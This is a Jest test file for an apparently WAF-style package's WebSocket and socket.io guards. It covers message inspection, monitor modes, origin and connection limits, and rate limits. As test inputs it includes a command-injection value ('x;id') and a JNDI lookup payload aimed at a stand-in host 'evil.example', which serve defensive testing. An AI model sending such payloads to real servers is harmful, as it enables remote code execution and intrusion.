const { EventEmitter } = require('events');
const { guardSocketIo, guardWebSocketServer, inspectMessage } = require('../lib/webSocketGuard');
const aiwaf = require('../index');

// Stand-ins with the shapes the ws and socket.io servers have.
function wsServer() {
  const wss = new EventEmitter();
  wss.connect = url => {
    const socket = new EventEmitter();
    socket.closed = null;
    socket.close = (code, reason) => { socket.closed = { code, reason }; };
    const received = [];
    wss.emit('connection', socket, { url });
    socket.on('message', data => received.push(String(Array.isArray(data) ? Buffer.concat(data) : data)));
    return { socket, received };
  };
  return wss;
}

test('ws: ordinary messages reach handlers, an attack closes the socket with 1008', async () => {
  const warn = jest.fn();
  const wss = wsServer();
  await guardWebSocketServer(wss, { logger: { warn } });
  const { socket, received } = wss.connect('/chat?room=1');
  socket.emit('message', Buffer.from('hello there'), false);
  socket.emit('message', Buffer.from(JSON.stringify({ q: "O'Reilly" })), false);
  socket.emit('message', Buffer.from('x;id'), false);
  socket.emit('message', Buffer.from('after close'), false);
  socket.emit('close');
  expect(received).toEqual(['hello there', '{"q":"O\'Reilly"}']);
  expect(socket.closed).toEqual({ code: 1008, reason: 'aiwaf' });
  expect(warn).toHaveBeenCalledWith({ event: 'aiwaf.websocket', mode: 'block', path: '/chat', rule: 'rce_command_injection' });
  expect(JSON.stringify(warn.mock.calls)).not.toContain('x;id');
});

test('ws: monitor passes and logs, off checks nothing, and too large closes with 1009', async () => {
  const warn = jest.fn();
  const monitored = wsServer();
  await guardWebSocketServer(monitored, { AIWAF_SQL_INJECTION_MODE: 'monitor', logger: { warn } });
  const one = monitored.connect('/ws');
  one.socket.emit('message', [Buffer.from('1 OR '), Buffer.from('1=1')], false);
  expect(one.received).toEqual(['1 OR 1=1']);
  expect(warn).toHaveBeenCalledWith(expect.objectContaining({ mode: 'monitor', rule: 'sql_breakout_numeric' }));
  const off = wsServer();
  await guardWebSocketServer(off, { AIWAF_SQL_INJECTION_MODE: 'off' });
  const two = off.connect('/ws');
  two.socket.emit('message', Buffer.from('x;id'), false);
  expect(two.received).toEqual(['x;id']);
  const small = wsServer();
  await guardWebSocketServer(small, { AIWAF_PAYLOAD_MAX_BYTES: 16, logger: { warn() {} } });
  const three = small.connect('/ws');
  three.socket.emit('message', new Uint8Array(Buffer.from('a'.repeat(100))).buffer, false);
  expect(three.socket.closed.code).toBe(1009);
  expect(() => guardWebSocketServer(wsServer(), { AIWAF_SQL_INJECTION_MODE: 'strict' })).rejects.toThrow();
});

test('socket.io: events are checked as JSON, and an attack disconnects', async () => {
  const io = new EventEmitter();
  const warn = jest.fn();
  await guardSocketIo(io, { logger: { warn } });
  const socket = { handshake: { url: '/socket.io/?EIO=4' }, middleware: [], disconnected: false,
    use(fn) { this.middleware.push(fn); }, disconnect() { this.disconnected = true; } };
  io.emit('connection', socket);
  const send = packet => new Promise(resolve => socket.middleware[0](packet, resolve));
  expect(await send(['chat', { text: 'hello' }, () => {}])).toBeUndefined();
  const error = await send(['chat', { text: '${jndi:ldap://evil.example/a}' }]);
  expect(error.message).toBe('rce_jndi_lookup');
  expect(socket.disconnected).toBe(true);
  expect(warn).toHaveBeenCalledWith({ event: 'aiwaf.websocket', mode: 'block', path: '/socket.io/', rule: 'rce_jndi_lookup' });
  const monitor = new EventEmitter();
  await guardSocketIo(monitor, { AIWAF_SQL_INJECTION_MODE: 'monitor', logger: { warn() {} } });
  const watched = { handshake: {}, middleware: [], use(fn) { this.middleware.push(fn); }, disconnect() {} };
  monitor.emit('connection', watched);
  expect(await new Promise(resolve => watched.middleware[0](['x', 'x;id'], resolve))).toBeUndefined();
  expect(await guardSocketIo(io, { AIWAF_SQL_INJECTION_MODE: 'off' })).toBe(io);
});

test('one message can be checked directly, and the package exports the guards', async () => {
  await require('../lib/wasmChecks').load();
  expect(inspectMessage('x;id')).toMatchObject({ rule: 'rce_command_injection', status: 403 });
  expect(inspectMessage('hello')).toBeNull();
  expect(inspectMessage({ a: 1 })).toBeNull();
  // The engine is an ES module, whose functions can't be replaced, so the guard gets a copy.
  const checks = require('../lib/wasmChecks');
  const engine = checks.get();
  const inspected = jest.fn(engine.sql_inspect);
  const get = jest.spyOn(checks, 'get').mockReturnValue({ ...engine, sql_inspect: inspected });
  expect(inspectMessage(Buffer.alloc(1000000, 65))).toEqual({ rule: 'payload_inspection_limit', status: 413 });
  expect(inspected.mock.calls[0][1]).toHaveLength(65537);
  get.mockRestore();
  const cyclic = {};
  cyclic.self = cyclic;
  expect(inspectMessage(cyclic)).toEqual({ rule: 'payload_inspection_limit', status: 413 });
  expect(aiwaf.guardWebSocketServer).toBe(guardWebSocketServer);
  expect(aiwaf.guardSocketIo).toBe(guardSocketIo);
  expect(aiwaf.inspectMessage).toBe(inspectMessage);
});

test('socket guards inherit AIWAF_PROFILE=monitor unless SQL mode is overridden', async () => {
  const profiles = require('../lib/profiles');
  const savedProfile = process.env.AIWAF_PROFILE;
  const savedSql = process.env.AIWAF_SQL_INJECTION_MODE;
  try {
    delete process.env.AIWAF_SQL_INJECTION_MODE;
    process.env.AIWAF_PROFILE = 'monitor';
    profiles.activate('balanced');

    // Registered before app profile changes to monitor -> dynamic profile inheritance keeps socket open.
    const warn = jest.fn();
    const wss = wsServer();
    await guardWebSocketServer(wss, { logger: { warn } });
    profiles.activate('monitor');
    const ws = wss.connect('/ws');
    ws.socket.emit('message', Buffer.from('x;id'), false);
    expect(ws.received).toEqual(['x;id']);
    expect(ws.socket.closed).toBeNull();
    expect(warn).toHaveBeenCalledWith(expect.objectContaining({ mode: 'monitor', rule: 'rce_command_injection' }));

    // Socket.IO also inherits monitor when mode is unset, and explicit override forces block.
    const io = new EventEmitter();
    await guardSocketIo(io, { logger: { warn } });
    const ioSock = { handshake: { url: '/socket.io/' }, middleware: [], disconnected: false,
      use(fn) { this.middleware.push(fn); }, disconnect() { this.disconnected = true; } };
    io.emit('connection', ioSock);
    expect(await new Promise(r => ioSock.middleware[0](['chat', 'x;id'], r))).toBeUndefined();
    expect(ioSock.disconnected).toBe(false);

    // Explicit AIWAF_SQL_INJECTION_MODE override wins over monitor profile.
    const wssOverride = wsServer();
    await guardWebSocketServer(wssOverride, { AIWAF_PROFILE: 'monitor', AIWAF_SQL_INJECTION_MODE: 'block', logger: { warn() {} } });
    const blocked = wssOverride.connect('/ws');
    blocked.socket.emit('message', Buffer.from('x;id'), false);
    expect(blocked.socket.closed).toEqual({ code: 1008, reason: 'aiwaf' });

    const wssEnvOverride = wsServer();
    process.env.AIWAF_SQL_INJECTION_MODE = 'off';
    await guardWebSocketServer(wssEnvOverride, { logger: { warn() {} } });
    const allowed = wssEnvOverride.connect('/ws');
    allowed.socket.emit('message', Buffer.from('x;id'), false);
    expect(allowed.received).toEqual(['x;id']);
  } finally {
    profiles.activate('balanced');
    if (savedProfile === undefined) delete process.env.AIWAF_PROFILE;
    else process.env.AIWAF_PROFILE = savedProfile;
    if (savedSql === undefined) delete process.env.AIWAF_SQL_INJECTION_MODE;
    else process.env.AIWAF_SQL_INJECTION_MODE = savedSql;
  }
});

describe('real servers', () => {
  const http = require('http');
  const WebSocket = require('ws');
  const { Server } = require('socket.io');
  const ioClient = require('socket.io-client');
  const listen = server => new Promise(resolve => server.listen(0, '127.0.0.1', () => resolve(server.address().port)));

  test('ws: messages reach the handler until an attack closes the socket with 1008', async () => {
    const server = http.createServer();
    const wss = new WebSocket.Server({ server });
    const warn = jest.fn();
    await guardWebSocketServer(wss, { logger: { warn } });
    const seen = [];
    wss.on('connection', socket => socket.on('message', data => { seen.push(String(data)); socket.send(`got ${data}`); }));
    const port = await listen(server);
    try {
      const client = new WebSocket(`ws://127.0.0.1:${port}/chat`);
      const replies = [];
      client.on('message', data => replies.push(String(data)));
      await new Promise(resolve => client.on('open', resolve));
      client.send('hello there');
      await new Promise(resolve => client.once('message', resolve));
      const closed = new Promise(resolve => client.on('close', code => resolve(code)));
      client.send(JSON.stringify({ q: '${jndi:ldap://evil.example/a}' }));
      expect(await closed).toBe(1008);
      expect(seen).toEqual(['hello there']);
      expect(replies).toEqual(['got hello there']);
      expect(warn).toHaveBeenCalledWith({ event: 'aiwaf.websocket', mode: 'block', path: '/chat', rule: 'rce_jndi_lookup' });
    } finally {
      wss.close();
      server.close();
    }
  });

  test('socket.io: events reach handlers until an attack disconnects the client', async () => {
    const server = http.createServer();
    const io = new Server(server);
    await guardSocketIo(io, { logger: { warn() {} } });
    const seen = [];
    io.on('connection', socket => socket.on('chat', (data, ack) => { seen.push(data); if (ack) ack('ok'); }));
    const port = await listen(server);
    const client = ioClient(`http://127.0.0.1:${port}`, { transports: ['websocket'], reconnection: false });
    try {
      await new Promise(resolve => client.on('connect', resolve));
      expect(await client.emitWithAck('chat', { text: "O'Reilly" })).toBe('ok');
      const gone = new Promise(resolve => client.on('disconnect', reason => resolve(reason)));
      client.emit('chat', { text: 'x;id' });
      expect(await gone).toBe('io server disconnect');
      expect(seen).toEqual([{ text: "O'Reilly" }]);
    } finally {
      client.close();
      io.close();
      server.close();
    }
  });
});

describe('handshake checks', () => {
  const http = require('http');
  const { WebSocketServer, WebSocket } = require('ws');
  const { originAllowed, handshakeGate } = require('../lib/webSocketGuard');

  test('origins match exactly, by subdomain, or any', () => {
    expect(originAllowed('https://a.example.com', ['https://*.example.com'])).toBe(true);
    expect(originAllowed('https://a.example.com:8443', ['https://*.example.com'])).toBe(false);
    expect(originAllowed(undefined, ['https://app.example.com'])).toBe(true);
    expect(originAllowed('https://x', ['*'])).toBe(true);
    expect(originAllowed('https://x', [])).toBe(true);
    expect(() => handshakeGate({ maxConnectionsPerIp: -1 })).toThrow('AIWAF_WEBSOCKET_MAX_CONNECTIONS_PER_IP');
    const gate = handshakeGate({ maxConnectionsPerIp: 1 });
    expect(gate.acquire('a')).toBe(true);
    expect(gate.acquire('a')).toBe(false);
    gate.release('a');
    gate.release('a');
    expect(gate.acquire('a')).toBe(true);
  });

  const listen = server => new Promise(resolve => server.listen(0, '127.0.0.1', () => resolve(server.address().port)));
  const attempt = (port, headers = {}, path = '/ws') => new Promise(resolve => {
    const socket = new WebSocket(`ws://127.0.0.1:${port}${path}`, { headers });
    socket.once('open', () => resolve({ status: 101, socket }));
    socket.once('unexpected-response', (_req, res) => resolve({ status: res.statusCode }));
    socket.once('error', () => resolve({ status: 0 }));
  });

  test('ws: refused handshakes get 403 before the app sees them; the count is per address', async () => {
    const server = http.createServer();
    const wss = new WebSocketServer({ server, verifyClient: (info, done) => done(info.req.headers['x-app'] !== 'no', 401) });
    const connections = [];
    wss.on('connection', socket => connections.push(socket));
    const warn = jest.fn();
    await guardWebSocketServer(wss, { allowedOrigins: 'https://app.example.com', maxConnectionsPerIp: 1, logger: { warn },
      authorize: async req => !String(req.url).includes('token=bad') });
    const port = await listen(server);
    try {
      expect((await attempt(port, { Origin: 'https://evil.example' })).status).toBe(403);
      expect((await attempt(port, {}, '/ws?token=bad')).status).toBe(403);
      expect((await attempt(port, { 'x-app': 'no' })).status).toBe(401); // The app's own verifyClient still runs.
      const first = await attempt(port, { Origin: 'https://app.example.com' });
      expect(first.status).toBe(101);
      expect((await attempt(port)).status).toBe(403);
      first.socket.close();
      await new Promise(resolve => setTimeout(resolve, 100));
      const again = await attempt(port);
      expect(again.status).toBe(101);
      again.socket.close();
      expect(connections.length).toBe(2);
      expect(warn.mock.calls.map(([event]) => event.rule)).toEqual(['websocket_origin', 'websocket_unauthorized', 'websocket_connection_limit']);
    } finally {
      wss.close();
      server.close();
    }
  });

  test('ws: monitor logs refusals and lets them in; a failing hook refuses', async () => {
    const server = http.createServer();
    const wss = new WebSocketServer({ server });
    const warn = jest.fn();
    await guardWebSocketServer(wss, { AIWAF_SQL_INJECTION_MODE: 'monitor', allowedOrigins: ['https://app.example.com'], logger: { warn } });
    const strict = new WebSocketServer({ noServer: true, verifyClient: info => info.req.headers['x-app'] !== 'no' });
    await guardWebSocketServer(strict, { authorize: () => { throw new Error('down'); }, logger: { warn() {} } });
    const plain = http.createServer();
    plain.on('upgrade', (req, socket, head) => strict.handleUpgrade(req, socket, head, ws => ws.close()));
    const port = await listen(server);
    const other = await listen(plain);
    try {
      const allowed = await attempt(port, { Origin: 'https://evil.example' });
      expect(allowed.status).toBe(101);
      allowed.socket.close();
      expect(warn).toHaveBeenCalledWith(expect.objectContaining({ mode: 'monitor', rule: 'websocket_origin' }));
      expect((await attempt(other)).status).toBe(403);
    } finally {
      wss.close();
      server.close();
      strict.close();
      plain.close();
    }
  });

  test('ws: a connection past the limit since its handshake is closed', async () => {
    const wss = new EventEmitter();
    wss.options = {};
    await guardWebSocketServer(wss, { maxConnectionsPerIp: 1, logger: { warn() {} } });
    const socket = () => Object.assign(new EventEmitter(), { close: jest.fn() });
    const req = { socket: { remoteAddress: '127.0.0.1' }, headers: {}, url: '/ws' };
    const one = socket();
    const two = socket();
    wss.emit('connection', one, req);
    wss.emit('connection', two, req);
    expect(one.close).not.toHaveBeenCalled();
    expect(two.close).toHaveBeenCalledWith(1008, 'aiwaf');
    const monitored = new EventEmitter();
    monitored.options = { verifyClient: info => Boolean(info) };
    await guardWebSocketServer(monitored, { AIWAF_SQL_INJECTION_MODE: 'monitor', maxConnectionsPerIp: 1, logger: { warn() {} } });
    const three = socket();
    monitored.emit('connection', socket(), req);
    monitored.emit('connection', three, req);
    expect(three.close).not.toHaveBeenCalled();
    const done = jest.fn();
    monitored.options.verifyClient({ req }, done);
    await new Promise(resolve => setTimeout(resolve, 10));
    expect(done).toHaveBeenCalledWith(true, 401);
  });

  test('socket.io: Engine.IO refuses handshakes before any namespace', async () => {
    const { Server } = require('socket.io');
    const { io: connect } = require('socket.io-client');
    const server = http.createServer();
    const io = new Server(server, { allowRequest: (req, done) => done(null, req.headers['x-app'] !== 'no') });
    const warn = jest.fn();
    await guardSocketIo(io, { allowedOrigins: 'https://app.example.com', maxConnectionsPerIp: 1, logger: { warn } });
    const port = await listen(server);
    const open = (extraHeaders = {}) => new Promise(resolve => {
      const client = connect(`http://127.0.0.1:${port}`, { transports: ['websocket'], extraHeaders, reconnection: false, timeout: 2000 });
      client.once('connect', () => resolve({ ok: true, client }));
      client.once('connect_error', () => { client.close(); resolve({ ok: false }); });
    });
    try {
      expect((await open({ Origin: 'https://evil.example' })).ok).toBe(false);
      expect((await open({ 'x-app': 'no' })).ok).toBe(false);
      const first = await open({ Origin: 'https://app.example.com' });
      expect(first.ok).toBe(true);
      expect((await open()).ok).toBe(false);
      first.client.close();
      await new Promise(resolve => setTimeout(resolve, 100));
      const again = await open();
      expect(again.ok).toBe(true);
      again.client.close();
      expect(warn.mock.calls.map(([event]) => event.rule)).toEqual(['websocket_origin', 'websocket_connection_limit']);
    } finally {
      io.close();
      server.close();
    }
  });

  test('socket.io: an engine connection past the limit is closed, unless monitored', async () => {
    const make = () => Object.assign(new EventEmitter(), { engine: Object.assign(new EventEmitter(), { opts: {} }) });
    const raw = () => Object.assign(new EventEmitter(), { close: jest.fn(), request: { socket: { remoteAddress: '127.0.0.1' }, headers: {} } });
    const io = make();
    await guardSocketIo(io, { maxConnectionsPerIp: 1, authorize: () => { throw new Error('down'); }, logger: { warn() {} } });
    const one = raw();
    const two = raw();
    io.engine.emit('connection', one);
    io.engine.emit('connection', two);
    expect(two.close).toHaveBeenCalled();
    const done = jest.fn();
    io.engine.opts.allowRequest({ headers: {}, url: '/' }, done);
    await new Promise(resolve => setTimeout(resolve, 10));
    expect(done).toHaveBeenCalledWith('Forbidden', false);
    const monitored = make();
    await guardSocketIo(monitored, { AIWAF_SQL_INJECTION_MODE: 'monitor', maxConnectionsPerIp: 1, logger: { warn() {} } });
    const three = raw();
    monitored.engine.emit('connection', raw());
    monitored.engine.emit('connection', three);
    expect(three.close).not.toHaveBeenCalled();
  });
});

describe('message rate', () => {
  const http = require('http');
  const WebSocket = require('ws');
  const { Server } = require('socket.io');
  const ioClient = require('socket.io-client');
  const { messageRate } = require('../lib/webSocketGuard');
  const listen = server => new Promise(resolve => server.listen(0, '127.0.0.1', () => resolve(server.address().port)));

  test('counts each connection in a sliding window', () => {
    let now = 0;
    const allow = messageRate({ maxMessages: 2, messageWindowSeconds: 10 }, () => now).counter();
    expect([allow(), allow(), allow()]).toEqual([true, true, false]);
    now = 10;
    expect([allow(), allow(), allow()]).toEqual([true, true, false]);
    expect(messageRate().active).toBe(false);
    expect(() => messageRate({ maxMessages: 1, messageWindowSeconds: 0 })).toThrow('MESSAGE_WINDOW');
    expect(() => messageRate({ maxMessages: -1 })).toThrow('MAX_MESSAGES');
    process.env.AIWAF_WEBSOCKET_MAX_MESSAGES = '30';
    process.env.AIWAF_WEBSOCKET_MESSAGE_WINDOW_SECONDS = '5';
    try {
      expect(messageRate()).toMatchObject({ active: true, limit: 30, window: 5 });
    } finally {
      delete process.env.AIWAF_WEBSOCKET_MAX_MESSAGES;
      delete process.env.AIWAF_WEBSOCKET_MESSAGE_WINDOW_SECONDS;
    }
  });

  test('ws: a client sending too fast is closed with 1008, even with message checks off', async () => {
    for (const mode of ['block', 'off']) {
      const server = http.createServer();
      const wss = new WebSocket.Server({ server });
      const warn = jest.fn();
      await guardWebSocketServer(wss, { AIWAF_SQL_INJECTION_MODE: mode, maxMessages: 2, messageWindowSeconds: 60, logger: { warn } });
      const seen = [];
      wss.on('connection', socket => socket.on('message', data => seen.push(String(data))));
      const port = await listen(server);
      try {
        const client = new WebSocket(`ws://127.0.0.1:${port}/chat`);
        await new Promise(resolve => client.on('open', resolve));
        const closed = new Promise(resolve => client.on('close', code => resolve(code)));
        for (const text of ['one', 'two', 'three']) client.send(text);
        expect(await closed).toBe(1008);
        expect(seen).toEqual(['one', 'two']);
        expect(warn).toHaveBeenCalledWith({ event: 'aiwaf.websocket', mode, path: '/chat', rule: 'websocket_message_rate' });
      } finally {
        wss.close();
        server.close();
      }
    }
  });

  test('socket.io: a client sending too fast is disconnected; monitor logs and passes', async () => {
    for (const mode of ['block', 'monitor']) {
      const server = http.createServer();
      const io = new Server(server);
      const warn = jest.fn();
      await guardSocketIo(io, { AIWAF_SQL_INJECTION_MODE: mode, maxMessages: 2, messageWindowSeconds: 60, logger: { warn } });
      const seen = [];
      io.on('connection', socket => socket.on('chat', (data, ack) => { seen.push(data); if (ack) ack('ok'); }));
      const port = await listen(server);
      const client = ioClient(`http://127.0.0.1:${port}`, { transports: ['websocket'], reconnection: false });
      try {
        await new Promise(resolve => client.on('connect', resolve));
        expect(await client.emitWithAck('chat', 1)).toBe('ok');
        expect(await client.emitWithAck('chat', 2)).toBe('ok');
        if (mode === 'block') {
          const gone = new Promise(resolve => client.on('disconnect', reason => resolve(reason)));
          client.emit('chat', 3);
          expect(await gone).toBe('io server disconnect');
          expect(seen).toEqual([1, 2]);
        } else {
          expect(await client.emitWithAck('chat', 3)).toBe('ok');
          expect(seen).toEqual([1, 2, 3]);
        }
        expect(warn.mock.calls.map(([event]) => event.rule)).toEqual(['websocket_message_rate']);
      } finally {
        client.close();
        io.close();
        server.close();
      }
    }
  });
});
